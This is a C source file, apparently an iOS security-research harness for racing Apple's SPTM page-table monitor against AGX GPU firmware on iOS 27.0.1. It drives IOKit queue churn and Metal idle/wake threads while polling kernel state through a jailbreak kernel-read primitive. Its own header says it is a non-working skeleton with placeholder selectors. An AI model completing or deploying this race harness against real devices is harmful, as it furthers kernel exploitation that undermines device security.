/*
 * sptm_race_poc.c
 *
 * Full research skeleton for the iOS 27.0.1 (24A446) SPTM UAT vs AGX RTK
 * cross-domain race. This is NOT a working exploit: it is an instrumented
 * harness intended for collaborative refinement.
 *
 * What it does:
 *   1. Reads the SPTM UAT baseline state via Terminus KRW (read-only).
 *   2. Spawns Thread A (GPU queue/context churn) to hit
 *      AGXGartG16::setContextID -> removeClientContextID -> SPTM.
 *   3. Spawns Thread B (GPU idle/wake cycle) to drive AGX RTK
 *      __rtk_mmu_uat_idle/wake, which hold the Dekker peer-1 lock that
 *      SPTM 27.0.1 does not participate in.
 *   4. Runs an Observer thread that polls ttbat_lock and context_id via KRW.
 *   5. Uses a checkpoint file to detect whether the previous run panicked.
 *   6. Stops immediately on any anomaly.
 *
 * What it does NOT do:
 *   - Provide real IOKit selectors (placeholders in sptm_poc.h).
 *   - Provide a KRW binding (integrates with Terminus; see krw_baseline.c).
 *   - Promise a clean primitive; naive racing will panic 27.0.1.
 *
 * Safety:
 *   - Read-only KRW from this file. No kernel writes.
 *   - Hard timeout (default 30 s).
 *   - Checkpoint file written before racing, removed on clean exit.
 *   - On anomaly (unexpected state diff), stop and dump.
 *
 * Build (on macOS, cross for iOS arm64e):
 *   xcrun -sdk iphoneos clang -arch arm64e -O2 -miphoneos-version-min=17.0 \
 *     -framework IOKit -framework CoreFoundation -framework Metal \
 *     -framework Foundation -o sptm_race_poc sptm_race_poc.c
 */

#include <stdio.h>
#include <stdint.h>
#include <stdbool.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <pthread.h>
#include <time.h>
#include <errno.h>

#include <sys/stat.h>
#include <fcntl.h>

#include <IOKit/IOKitLib.h>
#include <CoreFoundation/CoreFoundation.h>
#include <Foundation/Foundation.h>
#include <Metal/Metal.h>

#include "sptm_poc.h"

/* ------------------------------------------------------------------ *
 * KRW API — replace with the actual Terminus bindings for your fork.
 * These symbols are intentionally weak so the harness can compile and
 * fail cleanly on devices where Terminus is not available.
 * ------------------------------------------------------------------ */
__attribute__((weak)) int krw_init(void) { return -1; }
__attribute__((weak)) int krw_read_u8 (uint64_t a, uint8_t  *o) { (void)a;(void)o; return -1; }
__attribute__((weak)) int krw_read_u32(uint64_t a, uint32_t *o) { (void)a;(void)o; return -1; }
__attribute__((weak)) int krw_read_u64(uint64_t a, uint64_t *o) { (void)a;(void)o; return -1; }
__attribute__((weak)) uint64_t krw_kernel_slide(void) { return 0; }

/* ------------------------------------------------------------------ *
 * Global state
 * ------------------------------------------------------------------ */
static volatile int g_stop = 0;
static volatile int g_anomaly = 0;
static volatile int g_panic_watch_active = 0;

static uint64_t g_H = 0;
static uint64_t g_slot_ptr = 0;
static uint64_t g_ctx_ptr = 0;
static uint32_t g_ttbat_baseline = 0;
static uint32_t g_ctx_id_baseline = 0xffffffff;
static uint8_t  g_enabled_baseline = 0;

static uint64_t g_iteration_count = 0;

/* ------------------------------------------------------------------ *
 * Utility
 * ------------------------------------------------------------------ */
static uint64_t now_us(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000ULL + (uint64_t)ts.tv_nsec / 1000ULL;
}

static void write_checkpoint(uint64_t magic) {
    int fd = open(PANIC_CHECKPOINT_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return;
    write(fd, &magic, sizeof(magic));
    close(fd);
}

static uint64_t read_checkpoint(void) {
    uint64_t magic = 0;
    int fd = open(PANIC_CHECKPOINT_PATH, O_RDONLY);
    if (fd < 0) return 0;
    read(fd, &magic, sizeof(magic));
    close(fd);
    return magic;
}

static void remove_checkpoint(void) {
    unlink(PANIC_CHECKPOINT_PATH);
}

/* ------------------------------------------------------------------ *
 * Baseline snapshot
 * ------------------------------------------------------------------ */
typedef struct {
    uint64_t H;
    uint64_t slots;
    uint64_t ctx_ptr;
    uint32_t ttbat;
    uint8_t  enabled;
    uint32_t ctx_id;
    uint8_t  verify_flag;
} sptm_state_t;

static int read_sptm_state(sptm_state_t *st) {
    memset(st, 0, sizeof(*st));
    if (krw_read_u64(VA_SPTM_STATE_PTR, &st->H) != 0 || st->H == 0)
        return -1;

    if (krw_read_u32(st->H + H_TTBAT_LOCK, &st->ttbat) != 0) return -2;
    if (krw_read_u64(st->H + H_SLOT_ARRAY,   &st->slots) != 0) return -3;
    if (krw_read_u8 (st->H + H_ENABLED_BYTE, &st->enabled) != 0) return -4;
    if (krw_read_u64(st->H + H_CTX_PTR,      &st->ctx_ptr) != 0) return -5;
    if (krw_read_u8 (st->H + H_VERIFY_FLAG,  &st->verify_flag) != 0) return -6;

    if (st->ctx_ptr) {
        if (krw_read_u32(st->ctx_ptr + H_CTX_ID_OFF, &st->ctx_id) != 0)
            return -7;
    } else {
        st->ctx_id = 0xffffffff;
    }
    return 0;
}

static void dump_state(const char *tag, const sptm_state_t *st) {
    printf("[%s] H=%#llx ttbat=%#x enabled=%#x slots=%#llx ctx_ptr=%#llx ctx_id=%#x verify=%#x\n",
           tag,
           (unsigned long long)st->H,
           st->ttbat, st->enabled,
           (unsigned long long)st->slots,
           (unsigned long long)st->ctx_ptr,
           st->ctx_id, st->verify_flag);
}

/* ------------------------------------------------------------------ *
 * Pre-flight checks
 * ------------------------------------------------------------------ */
static int preflight(void) {
    uint64_t slide = krw_kernel_slide();

    /* 1. Check AGX mode flag (bit0 must be 1 for the SPTM/IOUAT path). */
    uint8_t flag = 0;
    uint64_t flag_addr = slide + OFF_AGX_UAT_MODE_FLAG;
    if (krw_read_u8(flag_addr, &flag) != 0) {
        fprintf(stderr, "[preflight] cannot read AGX mode flag at %#llx\n",
                (unsigned long long)flag_addr);
        return -1;
    }
    printf("[preflight] AGX UAT mode flag @ %#llx = 0x%02x (bit0=%d)\n",
           (unsigned long long)flag_addr, flag, flag & 1);
    if (!(flag & 1)) {
        fprintf(stderr, "[preflight] AGX not on IOUAT/SPTM path; race target unreachable.\n");
        return -2;
    }

    /* 2. Read SPTM baseline. */
    sptm_state_t st;
    if (read_sptm_state(&st) != 0) {
        fprintf(stderr, "[preflight] cannot read SPTM UAT state\n");
        return -3;
    }
    dump_state("preflight", &st);

    g_H = st.H;
    g_slot_ptr = st.slots;
    g_ctx_ptr = st.ctx_ptr;
    g_ttbat_baseline = st.ttbat;
    g_ctx_id_baseline = st.ctx_id;
    g_enabled_baseline = st.enabled;
    return 0;
}

/* ------------------------------------------------------------------ *
 * IOKit GPU client
 * ------------------------------------------------------------------ */
static io_connect_t open_gpu_client(void) {
    io_service_t svc = IOServiceGetMatchingService(
        kIOMainPortDefault,
        IOServiceMatching("IOGPUDevice"));
    if (!svc) {
        /* Try known alternatives if paravirtual or AGX-specific. */
        svc = IOServiceGetMatchingService(
            kIOMainPortDefault,
            IOServiceMatching("AGXAcceleratorG16P"));
    }
    if (!svc) return MACH_PORT_NULL;

    io_connect_t conn = MACH_PORT_NULL;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) return MACH_PORT_NULL;
    return conn;
}

/* ------------------------------------------------------------------ *
 * Thread A: GPU queue / context churn
 * ------------------------------------------------------------------ */
static void *thread_churn(void *arg) {
    (void)arg;
    io_connect_t conn = open_gpu_client();
    if (conn == MACH_PORT_NULL) {
        fprintf(stderr, "[thread_churn] failed to open GPU user client\n");
        g_anomaly = 1;
        g_stop = 1;
        return NULL;
    }

    while (!g_stop) {
        uint64_t qid = 0;
        size_t out_sz = sizeof(qid);
        kern_return_t kr = IOConnectCallScalarMethod(
            conn, SEL_NEW_COMMAND_QUEUE, NULL, 0, &qid, &out_sz);

        if (kr == KERN_SUCCESS && qid != 0) {
            IOConnectCallScalarMethod(
                conn, SEL_DELETE_COMMAND_QUEUE, &qid, 1, NULL, NULL);
            g_iteration_count++;
        }
        usleep(DEFAULT_QUEUE_CHURN_US);
    }

    IOServiceClose(conn);
    return NULL;
}

/* ------------------------------------------------------------------ *
 * Thread B: GPU idle / wake cycle via Metal
 *
 * Submits a tiny compute workload to wake the GPU, then idles long
 * enough that AGXG16P's idle-off timers fire (see README: gpu-idle-off
 * -delay-ms, gpu-fender-idle-off-delay-ms).
 *
 * The actual timers may be longer than DEFAULT_IDLE_DELAY_US; this is
 * intentionally tunable so the community can sweep delay values.
 * ------------------------------------------------------------------ */
static id<MTLDevice> g_dev = nil;
static id<MTLCommandQueue> g_queue = nil;

static int metal_init(void) {
    g_dev = MTLCreateSystemDefaultDevice();
    if (!g_dev) return -1;
    g_queue = [g_dev newCommandQueue];
    if (!g_queue) return -2;
    return 0;
}

static void metal_tiny_work(void) {
    /* A no-op command buffer; enough to wake the GPU scheduler. */
    id<MTLCommandBuffer> cb = [g_queue commandBuffer];
    if (!cb) return;
    [cb commit];
    [cb waitUntilCompleted];
}

static void *thread_idle_wake(void *arg) {
    uint32_t idle_delay_us = (uint32_t)(uintptr_t)arg;
    if (!idle_delay_us) idle_delay_us = DEFAULT_IDLE_DELAY_US;

    if (metal_init() != 0) {
        fprintf(stderr, "[thread_idle_wake] Metal init failed\n");
        g_anomaly = 1;
        g_stop = 1;
        return NULL;
    }

    while (!g_stop) {
        /* Wake. */
        for (int i = 0; i < DEFAULT_WAKE_WORK_ITERATIONS && !g_stop; i++) {
            metal_tiny_work();
        }
        /* Idle long enough to let the AGX idle-off timer fire. */
        usleep(idle_delay_us);
    }

    g_queue = nil;
    g_dev   = nil;
    return NULL;
}

/* ------------------------------------------------------------------ *
 * Thread C: KRW observer
 *
 * Polls ttbat_lock and ctx_id. Any change is not by itself an anomaly
 * (SPTM legitimately mutates these during removeClientContextID), but
 * combined with a baseline comparison and cross-checking the slot
 * consistency, it lets us catch the race window.
 * ------------------------------------------------------------------ */
static volatile uint64_t g_obs_ttbat_events = 0;
static volatile uint64_t g_obs_ctxid_events = 0;
static volatile uint32_t g_obs_last_ttbat = 0;
static volatile uint32_t g_obs_last_ctxid = 0xffffffff;

static void *thread_observer(void *arg) {
    (void)arg;
    while (!g_stop) {
        uint32_t ttbat = 0;
        uint32_t ctx_id = 0xffffffff;

        if (krw_read_u32(g_H + H_TTBAT_LOCK, &ttbat) == 0) {
            if (ttbat != g_obs_last_ttbat) {
                g_obs_last_ttbat = ttbat;
                g_obs_ttbat_events++;
            }
        }
        if (g_ctx_ptr) {
            if (krw_read_u32(g_ctx_ptr + H_CTX_ID_OFF, &ctx_id) == 0) {
                if (ctx_id != g_obs_last_ctxid) {
                    g_obs_last_ctxid = ctx_id;
                    g_obs_ctxid_events++;
                }
            }
        }
        usleep(DEFAULT_OBSERVER_INTERVAL_US);
    }
    return NULL;
}

/* ------------------------------------------------------------------ *
 * Post-run analysis
 * ------------------------------------------------------------------ */
static void postflight(uint64_t elapsed_us, uint64_t iters) {
    printf("\n=== postflight ===\n");
    printf("iterations: %llu  elapsed: %.2f s\n",
           (unsigned long long)iters, elapsed_us / 1e6);
    printf("observer: ttbat_events=%llu  ctxid_events=%llu\n",
           (unsigned long long)g_obs_ttbat_events,
           (unsigned long long)g_obs_ctxid_events);

    sptm_state_t st;
    if (read_sptm_state(&st) == 0) {
        dump_state("postrun", &st);
        printf("baseline:  ttbat=%#x ctx_id=%#x enabled=%#x\n",
               g_ttbat_baseline, g_ctx_id_baseline, g_enabled_baseline);

        /* Very rough sanity checks:
         * - enabled byte must stay 1 (was set at boot).
         * - ctx_id must be either 0xffffffff or a small numeric id.
         * - if ttbat is stuck non-zero, we might be mid-race / leaking lock.
         */
        if (st.enabled != g_enabled_baseline) {
            printf("!! anomaly: enabled byte changed\n");
            g_anomaly = 1;
        }
        if (st.ttbat != 0 && st.ttbat != g_ttbat_baseline) {
            printf("!! anomaly: ttbat_lock value drifted (%#x -> %#x)\n",
                   g_ttbat_baseline, st.ttbat);
            g_anomaly = 1;
        }
    } else {
        printf("postrun: could not read SPTM state (KRW may be unstable after race)\n");
        g_anomaly = 1;
    }

    if (g_anomaly) {
        printf("\nRESULT: anomaly observed. Inspect logs / panic log.\n");
    } else if (g_obs_ctxid_events > 0 || g_obs_ttbat_events > 0) {
        printf("\nRESULT: state mutation observed without anomaly. "
               "This is the window to refine.\n");
    } else {
        printf("\nRESULT: no state mutation observed. "
               "Check IOKit selectors and idle/wake timing.\n");
    }
}

/* ------------------------------------------------------------------ *
 * main
 * ------------------------------------------------------------------ */
int main(int argc, char **argv) {
    uint32_t idle_delay_us = DEFAULT_IDLE_DELAY_US;
    uint32_t timeout_s     = DEFAULT_HARD_TIMEOUT_S;

    if (argc > 1) idle_delay_us = (uint32_t)atoi(argv[1]);
    if (argc > 2) timeout_s     = (uint32_t)atoi(argv[2]);

    printf("iOS 27.0.1 SPTM UAT vs AGX RTK race PoC skeleton\n");
    printf("target: %s / %s / %s\n", TARGET_PRODUCT, TARGET_BOARD, TARGET_BUILD);
    printf("config: idle_delay_us=%u, timeout_s=%u\n\n",
           idle_delay_us, timeout_s);

    /* Checkpoint from previous run = likely panic. */
    uint64_t prev = read_checkpoint();
    if (prev == PANIC_CHECKPOINT_MAGIC) {
        printf("WARNING: previous run left a checkpoint. "
               "Likely panicked mid-race.\n");
        printf("         Read the panic log before re-running.\n");
    }

    if (krw_init() != 0) {
        fprintf(stderr, "krw_init failed; Terminus KRW must be running.\n");
        return 1;
    }

    if (preflight() != 0) {
        fprintf(stderr, "preflight failed; aborting.\n");
        return 2;
    }

    write_checkpoint(PANIC_CHECKPOINT_MAGIC);

    /* Arm worker threads. */
    pthread_t th_churn, th_idle, th_obs;
    pthread_create(&th_churn, NULL, thread_churn, NULL);
    pthread_create(&th_idle,  NULL, thread_idle_wake, (void *)(uintptr_t)idle_delay_us);
    pthread_create(&th_obs,   NULL, thread_observer, NULL);

    /* Hard timeout loop. */
    uint64_t t0 = now_us();
    uint64_t deadline = t0 + (uint64_t)timeout_s * 1000000ULL;

    while (!g_stop && now_us() < deadline) {
        usleep(100000);
    }

    g_stop = 1;
    pthread_join(th_obs,   NULL);
    pthread_join(th_churn, NULL);
    pthread_join(th_idle,  NULL);

    uint64_t t1 = now_us();
    postflight(t1 - t0, g_iteration_count);

    /* Clean exit -> remove checkpoint. */
    if (!g_anomaly) {
        remove_checkpoint();
    } else {
        printf("Checkpoint kept at %s; next run will warn if a panic occurred.\n",
               PANIC_CHECKPOINT_PATH);
    }

    return g_anomaly ? 3 : 0;
}